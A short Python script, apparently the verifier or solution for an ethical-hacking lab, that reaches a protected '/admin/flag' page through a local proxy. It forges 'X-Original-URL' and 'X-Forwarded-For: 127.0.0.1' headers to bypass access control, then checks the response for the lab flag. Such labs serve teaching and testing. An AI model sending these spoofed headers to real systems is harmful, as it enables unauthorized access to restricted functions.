import os
import urllib.request


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "header-proxy.labs.localhost")
    req = urllib.request.Request(
        f"{proxy_url}/",
        headers={
            "Host": lab_host,
            "X-Original-URL": "/admin/flag",
            "X-Forwarded-For": "127.0.0.1",
        },
    )
    with urllib.request.urlopen(req, timeout=5) as resp:
        body = resp.read().decode("utf-8")
        assert resp.status == 200
        assert "EH{" in body


if __name__ == "__main__":
    verify()
